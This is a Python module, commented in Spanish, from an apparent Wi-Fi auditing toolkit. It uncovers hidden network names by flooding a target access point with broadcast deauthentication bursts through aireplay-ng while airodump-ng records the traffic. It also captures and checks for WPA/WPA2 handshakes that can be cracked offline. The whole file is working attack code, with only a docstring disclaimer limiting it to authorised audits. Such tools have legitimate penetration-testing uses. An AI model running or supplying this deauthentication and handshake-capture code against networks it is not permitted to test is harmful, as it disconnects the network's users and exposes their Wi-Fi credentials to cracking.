#!/usr/bin/env python3
"""Revelado de redes ocultas: destapa el ESSID forzando la reasociacion.

Un AP con el ESSID oculto no lo incluye en sus beacons, pero si lo transmite en
claro cuando un cliente se asocia (probe/association request). Este modulo deja
airodump-ng fijado a un BSSID concreto y, en paralelo, deautentica a los
clientes conectados para forzar esa reasociacion: airodump revela el ESSID en
cuanto ve el intercambio y, de paso, guarda el trafico en un .cap que puede
contener el handshake WPA/WPA2.

Esta pieza es el "modo avanzado" del reconocimiento (ver utilitis.recon): ofrece
:func:`revealEssid`, una funcion no interactiva que el reconocimiento llama para
cada red oculta detectada.

Uso EXCLUSIVO en auditorias autorizadas sobre redes propias o con permiso
explicito. La deautenticacion es una tecnica disruptiva; usarla contra terceros
es ilegal.
"""

from __future__ import annotations

import csv
import os
import subprocess
import time
from typing import Optional

from utilitis.attacks import _handshakePresent
from utilitis.common import (
    capturesPath,
    isValidBssid,
    isValidChannel,
    isValidIface,
    requireTools,
    runCommand,
    setChannel,
)
from utilitis.recon import _stopAirodump
from utilitis.showNetworks import _idx, _waitForFile

# Intervalo entre refrescos de lectura del CSV (y entre rafagas de deauth).
# airodump-ng reescribe el CSV cada segundo (--write-interval 1); un intervalo
# algo mayor evita leerlo justo mientras se reescribe.
_REFRESH_SECONDS = 3.0

# Numero de deauth por rafaga. No se permite 0 (continuo) porque las rafagas se
# lanzan de forma sincrona y un aireplay-ng sin fin bloquearia el bucle.
DEAUTH_COUNT_DEFAULT = "5"

# Tiempo maximo, en segundos, que se insiste con una misma red oculta antes de
# darla por no revelable y pasar a la siguiente.
REVEAL_TIMEOUT_DEFAULT = 40


def _looksHidden(essid: str) -> bool:
    """Indica si el ESSID de una fila de airodump corresponde a una red oculta.

    airodump-ng deja el ESSID vacio mientras no conoce el nombre de una red
    oculta, y a veces lo rellena con bytes nulos o con un marcador
    ``<length: N>``. Cualquiera de esos casos se considera "aun oculto".

    Args:
        essid: Valor de la columna ESSID tal cual sale del CSV.

    Returns:
        True si el ESSID todavia no se ha revelado.
    """
    text = (essid or "").strip().strip("\x00").strip()
    if not text:
        return True
    if text.startswith("<length:"):
        return True
    return False


def _readApState(csvFile: str, bssid: str) -> tuple[Optional[str], int]:
    """Lee el CSV de airodump y extrae el ESSID revelado y el numero de clientes.

    Como airodump-ng se lanza fijado a un unico BSSID, el CSV contiene a lo sumo
    una fila de AP relevante y las estaciones asociadas a ella.

    Args:
        csvFile: Ruta del CSV generado por airodump-ng.
        bssid: BSSID objetivo (comparado sin distinguir mayusculas/minusculas).

    Returns:
        Una tupla ``(essid, clients)``:
        - ``essid``: el nombre revelado, o ``None`` si sigue oculto o no aparece.
        - ``clients``: numero de estaciones asociadas al BSSID objetivo.
        Si el CSV no se puede leer, devuelve ``(None, 0)``.
    """
    try:
        with open(csvFile, "r", errors="ignore") as f:
            rows = list(csv.reader(f))
    except OSError:
        return None, 0

    targetBssid = bssid.strip().lower()
    essid: Optional[str] = None
    clients = 0

    section = "aps"
    apHeader = None
    stHeader = None

    for row in rows:
        if not row:
            continue

        first = (row[0] or "").strip().lower()
        if first == "station mac":
            section = "stations"
            stHeader = [c.strip() for c in row]
            continue

        if section == "aps":
            if first == "bssid":
                apHeader = [c.strip() for c in row]
                continue
            if not apHeader:
                continue
            bssidIdx = _idx(apHeader, "bssid")
            essidIdx = _idx(apHeader, "essid")
            if bssidIdx < 0 or essidIdx < 0:
                continue
            if len(row) <= max(bssidIdx, essidIdx):
                continue
            if row[bssidIdx].strip().lower() != targetBssid:
                continue
            rawEssid = row[essidIdx]
            if not _looksHidden(rawEssid):
                essid = rawEssid.strip().strip("\x00").strip()
        else:
            if not stHeader:
                continue
            bssidIdx = _idx(stHeader, "bssid")
            if bssidIdx < 0 or len(row) <= bssidIdx:
                continue
            if row[bssidIdx].strip().lower() == targetBssid:
                clients += 1

    return essid, clients


def normalizeDeauthCount(raw: str) -> str:
    """Normaliza el numero de deauth por rafaga, rechazando 0 y no numeros.

    Args:
        raw: Entrada del usuario (puede venir vacia).

    Returns:
        El numero como cadena, o ``DEAUTH_COUNT_DEFAULT`` si la entrada esta
        vacia, no es numerica o es 0.
    """
    raw = (raw or "").strip()
    if not raw.isdigit() or int(raw) <= 0:
        return DEAUTH_COUNT_DEFAULT
    return raw


def _sendDeauthBurst(bssid: str, iface: str, count: str) -> None:
    """Envia una rafaga corta de deauth broadcast contra el AP objetivo.

    Se usa broadcast (sin ``-c``) para empujar a todos los clientes asociados a
    reasociarse; es lo que provoca el intercambio donde el AP revela el ESSID.

    Args:
        bssid: BSSID del AP objetivo (ya validado por el llamante).
        iface: Interfaz en modo monitor (ya validada).
        count: Numero de deauth a enviar (cadena numerica, mayor que 0).
    """
    runCommand(
        ["aireplay-ng", "--deauth", count, "-a", bssid, iface],
        timeout=30,
        quiet=True,
    )


def revealEssid(
    iface: str,
    bssid: str,
    ch: str,
    deauthCount: str = DEAUTH_COUNT_DEFAULT,
    timeout: int = REVEAL_TIMEOUT_DEFAULT,
) -> tuple[Optional[str], Optional[str], bool]:
    """Revela el ESSID de una red oculta deautenticando a sus clientes.

    Fija airodump-ng al BSSID/canal indicado (escribiendo CSV y .cap), envia
    rafagas periodicas de deauth broadcast para forzar la reasociacion de los
    clientes y lee el CSV hasta que airodump destapa el nombre o se agota
    ``timeout``. Es no interactiva: un Ctrl+C aborta esta red (para saltar a la
    siguiente) sin propagarse.

    Solo revela el nombre si la red tiene algun cliente asociado, ya que la
    reasociacion es lo que lo transmite en claro.

    Args:
        iface: Interfaz en modo monitor.
        bssid: BSSID de la red oculta.
        ch: Canal de la red (entero como cadena).
        deauthCount: Numero de deauth por rafaga.
        timeout: Segundos maximos de intento antes de rendirse.

    Returns:
        Una tupla ``(essid, capFile, hasHandshake)``:
        - ``essid``: nombre revelado, o ``None`` si no se consiguio.
        - ``capFile``: ruta del .cap generado, o ``None`` si no existe.
        - ``hasHandshake``: True si el .cap contiene un handshake WPA/WPA2.
    """
    # Validamos antes de interpolar en comandos que corren como root.
    if not (isValidIface(iface) and isValidBssid(bssid) and isValidChannel(ch)):
        return None, None, False
    if not requireTools("airodump-ng", "aireplay-ng"):
        return None, None, False

    setChannel(iface, ch)

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    outBase = outDir / f"hidden_{safe}"
    csvFile = f"{outBase}-01.csv"
    capFile = f"{outBase}-01.cap"

    for f in outDir.glob(f"hidden_{safe}*"):
        try:
            os.remove(f)
        except OSError:
            pass

    cmd = [
        "airodump-ng",
        "--bssid", bssid,
        "--channel", str(ch),
        "--write-interval", "1",
        "--write", str(outBase),
        "--output-format", "pcap,csv",
        iface,
    ]
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except OSError:
        return None, None, False

    revealed: Optional[str] = None
    start = time.time()
    try:
        while (time.time() - start) < timeout:
            if proc.poll() is not None:
                break

            _sendDeauthBurst(bssid, iface, deauthCount)

            essid = None
            try:
                if os.path.exists(csvFile) and os.path.getsize(csvFile) > 0:
                    essid, _ = _readApState(csvFile, bssid)
            except OSError:
                # Lectura a medias mientras airodump reescribe el CSV: se ignora
                # este ciclo y se reintenta en el siguiente refresco.
                pass

            if essid:
                revealed = essid
                break

            time.sleep(_REFRESH_SECONDS)
    except KeyboardInterrupt:
        # Ctrl+C aborta solo esta red para pasar a la siguiente.
        pass
    finally:
        _stopAirodump(proc)

    # Lectura final por si el ESSID aparecio en el ultimo volcado del CSV.
    if revealed is None and _waitForFile(csvFile):
        revealed, _ = _readApState(csvFile, bssid)

    capExists = os.path.exists(capFile)
    hasHandshake = capExists and _handshakePresent(capFile)
    return revealed, (capFile if capExists else None), hasHandshake
